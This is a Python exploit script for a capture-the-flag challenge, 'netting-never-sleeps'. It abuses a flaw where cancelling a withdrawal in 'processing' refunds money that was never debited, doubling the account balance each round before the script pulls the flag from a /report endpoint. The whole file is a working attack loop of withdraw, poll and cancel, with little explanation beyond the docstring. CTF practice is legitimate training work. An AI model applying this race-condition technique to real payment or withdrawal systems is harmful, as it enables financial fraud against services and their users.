#!/usr/bin/env python3
"""netting-never-sleeps: cancel of a 'processing' withdrawal refunds the amount,
but the debit only happens at settle -> cancel = free money. Double balance per round."""
import requests, json, time, uuid, sys
U = sys.argv[1] if len(sys.argv) > 1 else "https://netting.ctf.schlisa.org"
S = str(uuid.uuid4()); H = {"X-Session": S}
def bal(): return requests.get(U + "/balance", headers=H).json()["balance"]
def get(p): return requests.get(U + p, headers=H)

b = bal(); print("start", b)
rounds = 0
while b < 50000 and rounds < 15:
    rounds += 1
    r = requests.post(U + "/withdraw", json={"amount": b}, headers=H).json()
    wid = r["id"]
    # wait (polling gently) until the worker puts it in 'processing'
    for _ in range(40):
        st = get(f"/withdrawals/{wid}").json()["status"]
        if st == "processing": break
        time.sleep(0.25)
    c = requests.post(U + f"/cancel/{wid}", headers=H).json()
    print(rounds, c)
    time.sleep(1.2)  # let worker log settle_skipped before next round
    b = bal(); print("balance", b)
rep = get("/report"); print(rep.status_code, rep.text)
import re
m = re.search(r"LISATHON\{[^}]*\}", rep.text)
if m: open("flag.txt", "w").write(m.group(0) + "\n")
